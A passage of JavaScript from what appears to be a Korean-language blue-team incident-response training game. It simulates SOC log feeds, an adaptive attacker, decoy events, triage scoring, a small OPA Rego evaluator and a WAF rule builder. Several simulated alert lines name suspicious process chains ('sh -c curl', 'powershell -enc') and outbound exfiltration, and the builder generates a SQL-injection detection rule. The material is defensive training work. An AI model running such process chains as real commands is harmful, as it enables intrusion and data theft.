  if (M.ir.corr) toast(`🔎 ${diff.key === 'hard' ? '어려움' : '보통'}: 공격 라인이 빨강으로 표시되지 않을 수 있어요 — 내용을 읽고, EDR·NetFlow·SIEM 소스 ${corrSrcs.length}개를 교차검증해 식별하세요`, true);
  mTimer = setInterval(blueIRTick, 100);
  toast(`🚨 실시간 침해 경보! 공격자 프로파일: ${prof.icon} ${prof.nm}`, true);
}
function irRenderGoals() {
  const def = irDef(), ct = M.ir.contain;
  const names = ['식별(Triage)'].concat(def.consoles.map(c => c.goal));
  const done = (irTriaged() ? 1 : 0) + def.containKeys.filter(k => ct[k]).length;
  renderGoals(names, done);
}
function blueIRTick() {
  if (!M || !M.ir || M.won || M.lost) return;
  const ir = M.ir, def = irDef(), dt = 0.1;
  // 적응형 공격자: 서지(surge)가 활성이면 탈취 속도를 일시 가속. 단 근본 봉쇄(rateFactor)는 그대로 적용돼 root가 서지를 압도한다.
  const surge = (ir.ai && ir.tick < ir.ai.surgeUntil) ? ir.ai.surge : 1;
  let f = def.rateFactor(ir.contain);
  // 프로파일별 통제 효과 변조(합집계): 내부자 → 엣지만으론 덜 막힘 / 봇 → 레이트 계열이 더 잘 막음.
  const pk = ir.profile && ir.profile.key;
  if (pk === 'insider' && !irRootDone() && irEdgeDone()) f = f + (1 - f) * 0.55;       // 엣지 통제 약화(근본 적용 시 페널티 소멸 → 승리 가능)
  else if (pk === 'bot' && (ir.contain.cf || ir.contain.mfa)) f *= 0.6;                 // 레이트리밋·잠금이 봇에 특히 효과적
  ir.exfil = Math.min(100, ir.exfil + ir.rate * f * surge * dt);
  ir.phase = ir.exfil >= 90 ? 4 : ir.exfil >= 55 ? 3 : ir.exfil >= 25 ? 2 : 1;
  setMeter(ir.exfil); pressure(ir.exfil); ringHeat(ir.exfil / 100);
  updateMeterLblIR();
  ir.tick++;
  if (ir.tick - ir.lastEmit >= ir.emitEvery) {
    ir.lastEmit = ir.tick;
    // 가시성(visibility): 은밀한 프로파일(APT·내부자)은 공격 라인 일부를 정상 노이즈로 덮어 식별을 어렵게 한다.
    // 단, 바닥선(약 3.5초)마다 실제 공격 신호를 보장해 트리아지는 항상 가능.
    const vis = (ir.profile && ir.profile.visibility != null) ? ir.profile.visibility : 1;
    if (Math.random() < vis || (ir.tick - (ir.lastAtkTick || 0)) >= 35) { irEmit(def.nextLine(ir)); ir.lastAtkTick = ir.tick; }
    else irEmit((ir.corr && Math.random() < 0.5) ? irDecoyLine() : irLegitLine());   // 미끼 섞기(다중소스일 때)
  }
  // 다중소스 상관 증거 보장 발행: need 소스를 순환하며 주기적으로 공격 라인을 흘려 식별이 항상 가능하게
  if (ir.corr && !ir.triage.corr && ir.tick >= ir.corr.nextTick) {
    ir.corr.nextTick = ir.tick + ir.corr.every;
    const src = ir.corr.srcs[ir.corr.i % ir.corr.srcs.length]; ir.corr.i++;
    const cl = irCorrLines(ir)[src]; if (cl) irEmit(cl);
  }
  if (ir.tick % 22 === 0) irEmit((ir.corr && Math.random() < 0.4) ? irDecoyLine() : irLegitLine());   // 정상 트래픽 트리클 — 가용성 맥락(미끼 포함)
  if (ir.ai && ir.tick >= ir.ai.nextAdaptTick) irAttackerThink();
  if (ir.exfil >= 100) return loseBlueIR();
}
// ── 봉쇄 분류: edge(즉시/시간벌기) vs root(근본 원인) ──
function irRootDone() { const def = irDef(), rk = def.rootKeys || def.containKeys; return rk.every(k => M.ir.contain[k]); }
function irEdgeDone() { const def = irDef(), rk = new Set(def.rootKeys || []); return def.containKeys.some(k => !rk.has(k) && M.ir.contain[k]); }
// ── 적응형 공격자 AI: 주기적으로 '생각'하고 봉쇄 상태에 따라 반응 ──
function irAttackerThink() {
  const ir = M.ir, def = irDef(), ai = ir.ai;
  ai.nextAdaptTick = ir.tick + ai.adaptEvery;
  if (M.won || M.lost) return;
  if (def.containKeys.every(k => ir.contain[k])) return; // 완전 봉쇄 → 공격자 정지(승리 임박)
  if (irRootDone()) { // 근본 원인 제거됨 → 공격이 사실상 멈춤. 재시도 실패만 기록, 서지 없음
    irEmit({ src: 'suricata', sev: 'low', k: 'normal', t: `[**] 공격 재시도 실패 — 근본 원인 차단됨, 재진입 불가 (${def.rootKeys.join('·')} 적용) **]` });
    return;
  }
  ai.adaptCount++;
  irAAR('adapt', '공격자 적응 #' + ai.adaptCount + (irEdgeDone() ? ' — 엣지 우회 시도' : ''));
  const edge = irEdgeDone();
  const hold = ai.surgeHold || 1;
  // 공격자 피벗 대사 = 사건별 + 프로파일별 혼합
  const lines = (def.adaptLines || ['공격 경로 변경 시도']).concat((ir.profile && ir.profile.lines) || []);
  const pivot = lines[(ai.adaptCount - 1) % lines.length];
  ai.lastPivot = pivot;
  // edge만 적용(근본 미적용) → 공격자가 우회하며 완전 서지. 아무것도 안 함 → 완만한 가속.
  ai.surge = edge ? ai.surgeBase : (1 + (ai.surgeBase - 1) * 0.5);
  ai.surgeUntil = ir.tick + Math.round(30 * hold); // ~3초 (프로파일 OPSEC이 지속을 연장: APT는 더 길게)
  shake = Math.max(shake || 0, .5); alarm = 1;
  if (edge) {
    irEmit({ src: 'suricata', sev: 'critical', k: 'attack', pivot: true, ioc: [], t: `[**] 공격자 적응 — ${pivot} (엣지 차단 우회) **]` });
    toast('⚠️ 공격자 적응: ' + pivot, true);
    if (!ai.guided && ir.guide) { ai.guided = true; later(() => { if (M && M.ir && !M.won && !M.lost) toast('엣지 차단만으론 부족해요 — 근본 원인(코드·정책·MFA 등)을 고쳐야 공격자가 멈춰요'); }, 1500); }
    // 어려움: 가끔 이중 피벗(추가 로그 + 서지 연장)
    if (ai.doublePivot && Math.random() < 0.5) { const p2 = lines[ai.adaptCount % lines.length]; irEmit({ src: 'wazuh', sev: 'critical', k: 'attack', pivot: true, ioc: [], t: `[**] 2차 우회 — ${p2} **]` }); ai.surgeUntil = ir.tick + Math.round(45 * hold); }
  } else {
    irEmit({ src: 'suricata', sev: 'high', k: 'attack', pivot: true, ioc: [], t: `[**] 공격 가속 — ${pivot} **]` });
  }
}
function irLegitLine() {
  const u = 10 + Math.floor(Math.random() * 230);
  const pool = [
    `10.66.1.${u} - - "GET /dashboard HTTP/1.1" 200 — 정상 사용자 접속`,
    `10.66.1.${u} - - "POST /api/login HTTP/1.1" 200 — 정상 로그인 성공`,
    `10.66.1.${u} - - "GET /api/profile HTTP/1.1" 200 — 정상 API 호출`,
    `10.66.1.${u} - - "GET /products HTTP/1.1" 200 — 정상 페이지뷰`,
  ];
  return { src: 'access', sev: 'info', k: 'normal', t: pool[Math.floor(Math.random() * pool.length)] };
}
let irTs = 9 * 3600 + 14 * 60;
// 공격 라인을 눈에 띄게 빨강(.atk)으로 미리 표시할지 — 난이도로 스케일.
// 쉬움: 전부 표시(입문자 가이드) · 보통: 절반만(나머지는 내용으로 식별) · 어려움: 표시 안 함(초기 경보·피벗만 예외)
function irShouldFlag(s) {
  if (s.k !== 'attack') return false;
  if (s.pivot || s._alert) return true;              // 초기 경보·공격자 적응은 항상 보이게(맥락 제공)
  const diff = (M.diff && M.diff.key) || 'normal';
  if (diff === 'easy') return true;
  if (diff === 'hard') return false;
  let h = 0; const t = String(s.t); for (let i = 0; i < t.length; i++) h = (h * 31 + t.charCodeAt(i)) >>> 0;  // 보통: 텍스트 해시로 절반만
  return h % 2 === 0;
}
function irEmit(s) {
  if (!M || !M.ir) return;
  irTs += 1 + Math.floor(Math.random() * 3);
  const ts = `${String(Math.floor(irTs / 3600) % 24).padStart(2, '0')}:${String(Math.floor(irTs / 60) % 60).padStart(2, '0')}:${String(irTs % 60).padStart(2, '0')}`;
  const flag = irShouldFlag(s);
  const el = document.createElement('button'); el.type = 'button'; el.className = 'sline' + (flag ? ' atk' : '') + (s.pivot ? ' pivot' : ''); el.dataset.src = s.src;
  el.dataset.truth = s.k === 'attack' ? 'a' : 'n';   // 정답(공격 여부) — 시각 표시와 분리. 테스트/클릭 분류에 사용
  el.innerHTML = `<span class="ts">${ts}</span><span class="sev ${s.sev}">${sevLabel(s.sev)}</span><span class="tag"></span><span class="src ${s.src}">[${srcLabel(s.src)}]</span>${esc(s.t)}`;
  el.addEventListener('click', () => irClassify(s, el));
  // 침해 시작 시각(최초 공격 신호) 기록 — 체류 시간(dwell) 계산용
  if (s.k === 'attack' && M.ir.compromiseTick == null) M.ir.compromiseTick = M.ir.tick;
  const log = byId('slog'); log.appendChild(el); log.scrollTop = log.scrollHeight; SFX.blip(); alarm = Math.max(alarm, .3);
  applyLogFilter();
  while (log.children.length > 120) log.removeChild(log.firstChild);
}
// 라인 분류: 공격이면 식별 처리, 정상(미끼 포함)이면 오탐 비용
function irClassify(s, el) {
  if (!M || !M.ir || M.won || M.lost || el.dataset.t) return;
  funnelFirst('triage');
  if (s.k === 'attack') { irTag(s, el); return; }
  el.dataset.t = 'n'; el.classList.add('ok'); el.querySelector('.tag').textContent = '정상 · 오탐'; M.ir.fp++;
  irAAR('fp', '정상 신호를 공격으로 오분류(' + (s.src || '-') + ')');
  if ((M.diff && M.diff.key) === 'hard') { M.ir.availability = Math.max(0, M.ir.availability - 3); updateMeterLblIR(); }  // 어려움: 미끼 오분류에 가용성 비용
  toast('⚠️ 정상 신호를 공격으로 분류했어요(오탐) — 내용을 더 살펴 공격만 분류하세요', true);
}
function irTag(s, el) {
  if (!M || !M.ir || M.won || M.lost || el.dataset.t) return;
  el.dataset.t = 'a'; el.classList.add('mark'); el.querySelector('.tag').textContent = '🚨 공격';
  alarm = 1; SFX.alarm();
  byId('openSoc').classList.add('alert'); setTimeout(() => byId('openSoc').classList.remove('alert'), 800);
  const def = irDef(), was = irTriaged();
  (s.ioc || []).forEach(i => {
    if (i.type === 'corr') { // 다중소스 상관: 서로 다른 소스 ≥2개를 모아야 'corr' 키 완성
      addIOC(i);
      if (M.ir.corr) { const wasC = M.ir.triage.corr; M.ir.corr.got.add(i.val); if ([...M.ir.corr.need].every(x => M.ir.corr.got.has(x))) { M.ir.triage.corr = true; if (!wasC) irAAR('corr', '교차검증 완료 — ' + [...M.ir.corr.got].join('·')); } }
      return;
    }
    addIOC(i); const k = def.triageFromIoc(i); if (k && M.ir.triageNeeds.indexOf(k) >= 0) M.ir.triage[k] = true;
  });
  irAAR('triage', '공격 식별 — ' + (s.src || '-') + ' · ' + String(s.t || '').replace(/\s+/g, ' ').slice(0, 44));
  byId('sioc').hidden = false; irRenderGoals();
  if (!was && irTriaged()) { if (M.ir.triagedTick == null) M.ir.triagedTick = M.ir.tick; toast(def.triageToast(M.ir.inc) + ` · ⏳ 체류 ${irDwellSec()}s`); }
  if (M.ir.console) irOpenConsole(M.ir.console); // 콘솔 열려있으면 triage 상태 갱신
}
function irTriaged() { const needs = (M.ir && M.ir.triageNeeds) || irDef().triageNeeds, t = M.ir.triage; return needs.every(k => t[k]); }
// 체류 시간(초): 최초 공격 신호 → 식별 완료(미완이면 현재까지). tick=0.1초
function irDwellSec() {
  if (!M || !M.ir || M.ir.compromiseTick == null) return 0;   // 침해 시작 전에는 0
  const end = M.ir.triagedTick != null ? M.ir.triagedTick : M.ir.tick;
  return Math.max(0, Math.round((end - M.ir.compromiseTick) / 10));
}
// 다중소스 상관 증거 라인(EDR·NetFlow·SIEM) — 사건별 특정 값을 일반화해 생성. 전부 truth=attack.
function irCorrLines(ir) {
  const inc = ir.inc || {}, host = (M && M.hostname) || 'ubuntu-arena';
  const who = inc.atkIp || (inc.botIps && inc.botIps[0]) || inc.attacker || 'unknown';
  return {
    edr: { src: 'edr', sev: 'high', k: 'attack', ioc: [{ type: 'corr', val: 'edr' }], t: `edr · 비정상 프로세스 체인: ${['sh -c curl', 'python3', 'powershell -enc'][rint(0, 2)]} ← 웹/앱 프로세스가 생성, 외부 연결 시도 (연계: ${who})` },
    netflow: { src: 'netflow', sev: 'high', k: 'attack', ioc: [{ type: 'corr', val: 'netflow' }], t: `netflow · ${host} → ${who} 지속 세션 ${rint(2, 44)}MB 아웃바운드 — 베이스라인 대비 급증(비정상 egress)` },
    siem: { src: 'siem', sev: 'critical', k: 'attack', ioc: [{ type: 'corr', val: 'siem' }], t: `siem · 상관규칙 발화 — 인증 이상 + 대용량 egress 동시 관측, 데이터 반출 의심 (${who})` },
  };
}
// 미끼(decoy): 의심스러워 보이지만 실제로는 정상인 이벤트. 난이도가 높을수록 자주·그럴듯하게 섞인다.
function irDecoyLine() {
  const u = 10 + Math.floor(Math.random() * 230);
  const pool = [
    { src: 'siem', sev: 'medium', t: `siem · 다수 404 from 10.66.1.5 — 등록된 취약점 스캐너(화·목 정기 점검 창), 화이트리스트 IP` },
    { src: 'edr', sev: 'medium', t: `edr · powershell.exe ← explorer.exe (서명됨) — 관리자 PnP 드라이버 업데이트(정상)` },
    { src: 'netflow', sev: 'low', t: `netflow · 10.66.1.5 → 185.12.0.9:443 ${rint(1, 6)}.${rint(0, 9)}MB — 소프트웨어 업데이트 CDN(정상)` },
    { src: 'edr', sev: 'medium', t: `edr · backup-agent.exe → \\\\nas\\backups (스케줄 03:00 백업 창, 서명됨)` },
    { src: 'siem', sev: 'low', t: `siem · 승인된 침투테스트 창 공지 — 10.66.9.7 (레드팀, 변경관리 CHG-${rint(1000, 9999)})` },
    { src: 'netflow', sev: 'low', t: `netflow · 10.66.1.${u} → 10.66.2.20:3306 ${rint(1, 9)}00KB — 정상 리포팅 배치(내부)` },
    { src: 'access', sev: 'info', t: `10.66.1.${u} - - "GET /metrics HTTP/1.1" 200 — Prometheus 스크레이프(정상)` },
  ];
  const n = pool[Math.floor(Math.random() * pool.length)]; n.k = 'normal'; return n;
}
function irDashboard() {
  M.ir.console = null;
  const def = irDef(), ct = M.ir.contain;
  const row = c => `<button type="button" class="ir-tool${ct[c.key] ? ' done' : ''}" data-con="${c.key}"><span class="ir-ticon">${c.icon}</span><span class="ir-tinfo"><b>${c.title} ${ct[c.key] ? '✓' : ''}</b><small>${c.sub}</small></span></button>`;
  byId('sact').innerHTML = `<div class="ir-dash">
    <div class="ir-dhead">🧰 봉쇄 콘솔 — 공격을 식별한 뒤, 완전 장악 전에 손으로 처리하세요</div>
    ${def.consoles.map(row).join('')}
    <div class="ir-note">${M.ir.strict ? '※ 어려움: 먼저 로그에서 공격을 식별해야 콘솔이 정확히 동작해요.' : '팁: 로그의 🚨 공격 라인을 눌러 출발지·대상·기법을 식별하세요.'}</div>
  </div>`;
  byId('sact').querySelectorAll('.ir-tool').forEach(b => b.addEventListener('click', () => irOpenConsole(b.dataset.con)));
}
function irConsoleShell(title, bodyHtml) {
  byId('sact').innerHTML = `<div class="ir-con"><div class="ir-conhead"><button type="button" class="ir-back">← 대시보드</button><b>${title}</b></div>${bodyHtml}</div>`;
  byId('sact').querySelector('.ir-back').addEventListener('click', () => irDashboard());
}
const IR_CONSOLES = { waf: irConWaf, vault: irConVault, code: irConCode, session: irConSession, fw: irConFw, cookie: irConCookie, token: irConToken, gateway: irConGateway, opa: irConOpa, cf: irConCloudflare, ts: irConTailscale, mfa: irConMfa };
function irWarn() { return (M.ir.strict && !irTriaged()) ? `<div class="ir-warn">⚠️ 아직 공격을 식별하지 않았어요. 로그의 🚨 라인을 눌러 출발지·대상·기법을 확인하면 조치를 정확히 겨냥할 수 있어요.</div>` : ''; }
// AAR용 경량 이벤트 로그(방패) — 추가만 하는 안전한 기록. 승패/점수/봉쇄 로직은 건드리지 않는다.
function irAAR(kind, label) { try { if (M && M.ir && M.ir.aarLog) M.ir.aarLog.push({ tick: M.ir.tick || 0, kind, label: String(label || '') }); } catch (e) {} }
function irContain(key, toastMsg, logLine) {
  if (M.ir.contain[key]) return;
  M.ir.contain[key] = true; SFX.ok(); toast(toastMsg);
  const def = irDef(), con = (def.consoles || []).find(c => c.key === key);
  irAAR('contain', (con ? con.title : key) + (def.rootKeys && def.rootKeys.indexOf(key) >= 0 ? ' (근본)' : ''));
  if (logLine) irEmit(logLine);
  irRenderGoals(); irCheckWin();
}
function irOpenConsole(which) {
  funnelFirst('console');
  M.ir.console = which;
  const fn = IR_CONSOLES[which]; if (fn) fn(M.ir.inc);
}
/* ── 미니 정책/요청 평가 엔진 — 설정을 샘플 요청으로 실제 평가(공격 차단 + 정상 허용) ── */
// OPA Rego 서브셋 평가기
// 중괄호를 인식하는 스캐너로 규칙 블록을 추출 — allow 뿐 아니라 헬퍼 규칙(is_admin { … })도 수집.
// 집합 리터럴 {"a","b"} 가 본문에 있어도 규칙 블록으로 오인하지 않도록 균형 중괄호로 본문을 자른다.
function regoParsePolicy(src) {
  const clean = String(src).replace(/#.*$/gm, '');
  let def = false; const dm = clean.match(/default\s+allow\s*=\s*(true|false)/i); if (dm) def = /true/i.test(dm[1]);
  const rules = [], helpers = {};
  const head = /(^|[\n;])[ \t]*([A-Za-z_]\w*)[ \t]*(?:=[ \t]*true[ \t]*)?\{/;
  let i = 0;
  while (i < clean.length) {
    const m = head.exec(clean.slice(i));
    if (!m) break;
    const name = m[2].toLowerCase();
    let j = i + m.index + m[0].length, depth = 1;      // j = 여는 '{' 바로 다음
    for (; j < clean.length && depth > 0; j++) { if (clean[j] === '{') depth++; else if (clean[j] === '}') depth--; }
    const body = regoSplitConds(clean.slice(i + m.index + m[0].length, j - 1));
    // 같은 이름의 규칙을 여러 번 정의하면 OR(실제 Rego의 다중 정의 규칙) — 헬퍼도 정의 배열로 모은다.
    if (name === 'allow') rules.push(body); else if (name !== 'default') (helpers[name] = helpers[name] || []).push(body);
    i = j;
  }
  if (/(^|\n)\s*allow\s*=\s*true\s*(?:#|$|\n)/i.test(clean)) rules.push([]); // 무조건 허용
  return { def, rules, helpers };
}
// 조건 분리: 줄바꿈·세미콜론 기준, 단 중괄호·대괄호·소괄호 안은 보존(집합/배열 리터럴)
function regoSplitConds(body) {
  const out = []; let depth = 0, cur = '';
  for (const ch of String(body)) {
    if (ch === '{' || ch === '[' || ch === '(') depth++;
    else if (ch === '}' || ch === ']' || ch === ')') depth--;
    if ((ch === '\n' || ch === ';') && depth <= 0) { if (cur.trim()) out.push(cur.trim()); cur = ''; continue; }
    cur += ch;
  }
  if (cur.trim()) out.push(cur.trim());
  return out;
}
function regoSplitTop(s) {
  const out = []; let depth = 0, cur = '';
  for (const ch of String(s)) {
    if ('{[('.includes(ch)) depth++; else if ('}])'.includes(ch)) depth--;
    if (ch === ',' && depth <= 0) { if (cur.trim()) out.push(cur.trim()); cur = ''; continue; }
    cur += ch;
  }
  if (cur.trim()) out.push(cur.trim());
  return out;
}
// 참조 해석 — 다중 값 반환. [_] 와이일드카드·미바인딩 인덱스 변수는 컬렉션 전체로 존재 확장(some i / [_]).
function regoResolveIdx(ref, input) {
  let r = String(ref).trim();
  if (r === 'input') return [input];
  if (r.startsWith('input.')) r = r.slice(6); else if (r.startsWith('data.')) r = r.slice(5);
  let cur = [input];
  for (let seg of r.split('.')) {
    const idxParts = []; seg = seg.replace(/\[([^\]]+)\]/g, (_, k) => { idxParts.push(k.trim()); return ''; });
    const next = [];
    for (const c of cur) {
      let layer = [seg ? (c == null ? undefined : c[seg]) : c];
      for (const ip of idxParts) {
        const nl = [];
        for (const b of layer) {
          if (b == null) continue;
          if (/^-?\d+$/.test(ip)) nl.push(b[+ip]);
          else if ((/^".*"$/.test(ip)) || /^'.*'$/.test(ip)) nl.push(b[ip.slice(1, -1)]);
          else { if (Array.isArray(b)) b.forEach(x => nl.push(x)); else if (b && typeof b === 'object') Object.values(b).forEach(x => nl.push(x)); } // _ 또는 some 변수 → 존재 확장
        }
        layer = nl;
      }
      layer.forEach(x => next.push(x));
    }
    cur = next;
  }
  return cur;
}
function regoResolve(ref, input) { const a = regoResolveIdx(ref, input); return a.length ? a[0] : undefined; }
// 리터럴 또는 참조 → 값 배열
function regoValMulti(tok, input) {
  tok = String(tok).trim();
  if (/^".*"$/.test(tok) || /^'.*'$/.test(tok)) return [tok.slice(1, -1)];
  if (/^-?\d+(\.\d+)?$/.test(tok)) return [parseFloat(tok)];
  if (/^true$/i.test(tok)) return [true]; if (/^false$/i.test(tok)) return [false];
  return regoResolveIdx(tok, input);
}
function regoVal(tok, input) { const a = regoValMulti(tok, input); return a.length ? a[0] : undefined; }
// 집합/배열 리터럴 {"a","b"} · ["a","b"] · 또는 컬렉션 참조 → 멤버 값 배열
function regoSetMembers(tok, input) {
  tok = String(tok).trim();
  if ((tok[0] === '{' && tok[tok.length - 1] === '}') || (tok[0] === '[' && tok[tok.length - 1] === ']')) {
    const out = []; regoSplitTop(tok.slice(1, -1)).forEach(p => regoValMulti(p, input).forEach(v => out.push(v))); return out;
  }
  return regoResolveIdx(tok, input);
}
function regoLooseEq(a, b) { return a === b || String(a) === String(b); }
function regoApply(av, op, bv) {
  switch (op) {
    case '==': return regoLooseEq(av, bv);
    case '!=': return !regoLooseEq(av, bv);
    case '>': return parseFloat(av) > parseFloat(bv);
    case '<': return parseFloat(av) < parseFloat(bv);
    case '>=': return parseFloat(av) >= parseFloat(bv);
    case '<=': return parseFloat(av) <= parseFloat(bv);
  } return false;
}
// 단일 조건 평가 — not · in · 비교 · 헬퍼 규칙 참조 · truthy 참조
function regoCond2(input, cond, pol, depth) {
  cond = String(cond).trim(); if (!cond) return true;
  if (/^true$/i.test(cond)) return true; if (/^false$/i.test(cond)) return false;
  const nm = cond.match(/^not\s+(.+)$/i); if (nm) return !regoCond2(input, nm[1], pol, depth);
  const im = cond.match(/^(.+?)\s+in\s+(.+)$/i);
  if (im) { const lv = regoValMulti(im[1], input), set = regoSetMembers(im[2], input); return lv.some(x => set.some(y => regoLooseEq(x, y))); }
  const m = cond.match(/^(.+?)\s*(==|!=|>=|<=|>|<)\s*(.+)$/);
  if (!m) {
    const t = cond.trim().toLowerCase();
    // 헬퍼 규칙 참조 — 같은 이름의 여러 정의는 OR(어느 하나라도 참이면 참)
    if (pol && pol.helpers && t in pol.helpers) return pol.helpers[t].some(b => regoEvalBody(b, input, pol, depth + 1));
    return regoValMulti(cond, input).some(v => v !== undefined && v !== null && v !== false && v !== '');
  }
  const avs = regoValMulti(m[1], input), op = m[2], bvs = regoValMulti(m[3], input);
  return avs.some(av => bvs.some(bv => regoApply(av, op, bv)));   // 존재 의미(some/[_])
}
// 규칙 본문: some 선언은 힌트로 제거(실제 존재 확장은 참조 해석에서 처리), 나머지 조건 전부 AND
function regoEvalBody(body, input, pol, depth) {
  if (depth > 6) return false;
  const conds = (body || []).filter(c => !/^some\s+/i.test(String(c).trim()));
  return conds.every(c => { try { return regoCond2(input, c, pol, depth); } catch (e) { return false; } });
}
function regoEvalPolicy(pol, input) {
  for (const rule of pol.rules) { try { if (regoEvalBody(rule, input, pol, 0)) return true; } catch (e) {} }
  return pol.def;
}
const AUTHZ_SAMPLES = [
  { name: '관리자 → /api/admin', expect: true, input: { user: { role: 'admin', id: 1 }, path: ['api', 'admin', 'users'], resource: { owner: 9 }, method: 'GET' } },
  { name: '일반 사용자 → /api/admin', expect: false, input: { user: { role: 'user', id: 2 }, path: ['api', 'admin', 'users'], resource: { owner: 9 }, method: 'GET' } },
  { name: '소유자 → 자기 리소스', expect: true, input: { user: { role: 'user', id: 2 }, path: ['api', 'users', '2'], resource: { owner: 2 }, method: 'GET' } },
  { name: 'IDOR(타인 리소스)', expect: false, input: { user: { role: 'user', id: 2 }, path: ['api', 'users', '5'], resource: { owner: 5 }, method: 'GET' } },
  { name: '미인증 요청', expect: false, input: { user: { role: '', id: 0 }, path: ['api', 'admin'], resource: { owner: 9 }, method: 'GET' } },
  // 그룹 클레임 기반 RBAC — role은 user지만 groups에 admin 포함 → 허용(배열 멤버십 [_]/in 필요)
  { name: '감사 그룹(groups) → /api/admin', expect: true, input: { user: { role: 'user', id: 7, groups: ['dev', 'admin'] }, path: ['api', 'admin', 'users'], resource: { owner: 9 }, method: 'GET' } },
];
function regoValidate(src) {
  let pol; try { pol = regoParsePolicy(src); } catch (e) { return { ok: false, msg: '정책을 해석할 수 없어요 — 문법을 확인하세요.' }; }
  if (!pol.rules.length && pol.def === false) return { ok: false, msg: '허용 규칙(allow { ... })이 없어 정상 요청까지 전부 거부돼요 — 역할/소유권 규칙을 추가하세요.' };
  for (const s of AUTHZ_SAMPLES) {
    let got; try { got = regoEvalPolicy(pol, s.input); } catch (e) { return { ok: false, msg: '정책 평가 중 오류 — 문법을 확인하세요.' }; }
    if (got !== s.expect) {
      const why = s.expect
        ? (s.name.includes('그룹')
          ? `정상 요청 "${s.name}"이 거부됐어요 — role 외에 그룹 클레임도 관리자로 인정해야 해요. 예) allow { input.user.groups[_] == "admin" } 또는 input.user.role in {"admin"}.`
          : `정상 요청 "${s.name}"이 거부됐어요 — 규칙이 과도하게 좁아요(가용성 저하).`)
        : `권한 없는 요청 "${s.name}"이 허용됐어요 — ${s.name.includes('IDOR') ? '소유권 검증(input.user.id == input.resource.owner)' : s.name.includes('admin') ? '역할 검증(input.user.role == "admin")' : '기본 거부(default allow = false)'}가 필요해요.`;
      return { ok: false, msg: why, fp: !!s.expect };
    }
  }
  return { ok: true };
}
// 요청 시뮬레이터: decide(req) → 'block' | 'allow'. 공격 샘플은 block, 정상 샘플은 allow 여야 통과.
function irSim(samples, decide) {
  for (const s of samples) {
    let d; try { d = decide(s.req); } catch (e) { return { ok: false, msg: '설정을 평가할 수 없어요.' }; }
    if (s.attack && d !== 'block') return { ok: false, msg: s.fail };
    if (!s.attack && d !== 'allow') return { ok: false, msg: s.fail, fp: true };
  }
  return { ok: true };
}
// 공격 차단 여부와 정상 트래픽 영향(오탐)을 분리 집계 — 트레이드오프 판정용
function irSimGraded(samples, decide) {
  let attackFail = null, legitFail = null, legitBlocked = 0;
  for (const s of samples) {
    let d; try { d = decide(s.req); } catch (e) { return { err: true }; }
    if (s.attack && d !== 'block' && !attackFail) attackFail = s.fail;
    if (!s.attack && d !== 'allow') { legitBlocked++; if (!legitFail) legitFail = s.fail; }
  }
  return { attacksBlocked: !attackFail, attackFail, legitBlocked, legitFail };
}
// 가용성 차감 + 오탐 기록 + 정상 사용자 차단 로그
function irAvailHit(n, logMsg) {
  M.ir.availability = Math.max(0, M.ir.availability - n);
  M.ir.fp++; M.ir.overCount++;
  if (logMsg) irEmit({ src: 'access', sev: 'medium', k: 'normal', t: logMsg });
  updateMeterLblIR();
}
// 구조화 콘솔의 트레이드오프 판정: 공격만 막으면 이상적(가용성 유지), 정상까지 막으면 과차단(가용성 비용)
// 쉬움/보통: 과차단이어도 봉쇄(가용성 페널티) · 어려움: 과차단은 봉쇄 실패(재튜닝 필요)
function irTradeoff(g, okMsg, name) {
  if (g.err) return { ok: false, msg: '설정을 평가할 수 없어요.' };
  if (!g.attacksBlocked) return { ok: false, msg: g.attackFail };     // 공격이 샌다 → 절대 봉쇄 아님
  if (g.legitBlocked === 0) return { ok: true, msg: okMsg };          // 이상적: 공격 차단 + 정상 허용
  const diff = M.diff.key, hit = diff === 'hard' ? 28 : diff === 'normal' ? 15 : 8;
  if (diff === 'hard') {
    irAvailHit(hit, `⚠️ ${name} 과차단 — 정상 사용자 다수 차단(오탐), 가용성 급락`);
    return { ok: false, msg: `공격은 막았지만 정상 트래픽도 차단돼 가용성이 급락했어요(-${hit}%) — 범위를 좁혀 재시도하세요. ${g.legitFail || ''}` };
  }
  irAvailHit(hit, `⚠️ ${name} 과차단 — 정상 사용자 일부 차단(오탐), 가용성 -${hit}%`);
  return { ok: true, over: true, msg: `공격은 차단됐지만 정상 트래픽 일부가 막혀 가용성이 ${hit}% 떨어졌어요(오탐) — ${g.legitFail || '범위를 더 좁히는 게 좋아요.'}` };
}
function updateMeterLblIR() {
  if (!M || !M.ir) return; const def = irDef();
  const av = Math.round(M.ir.availability);
  const dwell = M.ir.compromiseTick != null ? ` · ⏳ 체류 ${irDwellSec()}s${M.ir.triagedTick != null ? '(식별완료)' : ''}` : '';
  byId('meterLbl').textContent = def.meterBase + ' · ' + def.phaseLabel(M.ir.exfil) + (av < 100 ? ` · 가용성 ${av}%` : '') + dwell;
}
function irConWaf(inc) {
  irConsoleShell('🛡️ WAF 규칙 빌더 (ModSecurity / Cloudflare)', irWarn() + `
      <label class="ir-f">대상 필드 <select id="wafField"><option value="query">Query 파라미터</option><option value="uri">URI 전체</option><option value="body">Body</option></select></label>
      <label class="ir-f">파라미터 이름 <input id="wafParam" placeholder="예: id" autocomplete="off" spellcheck="false"></label>
      <label class="ir-f">매칭 <select id="wafMatch"><option value="sqli">SQLi 시그니처(libinjection)</option><option value="regex">정규식</option><option value="all">모든 요청</option></select></label>
      <label class="ir-f">Paranoia Level <select id="wafPL"><option value="1">PL1 (느슨 — 변종 누락)</option><option value="2" selected>PL2 (권장)</option><option value="3">PL3 (엄격 — 오탐↑)</option></select></label>
      <label class="ir-f">동작 <select id="wafAction"><option value="block">Block(차단)</option><option value="challenge">Challenge</option><option value="log">Log only</option></select></label>
      <button type="button" class="ir-apply" id="wafApply">규칙 적용</button>
      <div class="ir-out" id="wafOut"></div>`);
  byId('wafApply').addEventListener('click', () => {
    const field = byId('wafField').value, param = byId('wafParam').value.trim(), match = byId('wafMatch').value, action = byId('wafAction').value;
    const pl = parseInt(byId('wafPL').value, 10) || 2;
    const rule = `SecRule ARGS${field === 'query' ? ":" + (param || '?') : field === 'uri' ? ":REQUEST_URI" : "_POST"} "@detectSQLi" "id:942100,phase:2,paranoia:${pl},${action === 'block' ? 'deny,status:403' : action === 'challenge' ? 'redirect:/challenge' : 'pass,log'}"`;
    // 플레이어 설정 → 차단 판정기. 샘플(공격+정상)을 통과시켜 공격만 막는지 + 정상은 살리는지 검증.
    const targets = req => (field === req.field && (field !== 'query' || param === req.param));
    const blocks = req => {
      if (action === 'log') return false;                       // 탐지만, 차단 X
      if (!targets(req)) return false;                           // 대상 필드/파라미터가 아니면 미적용
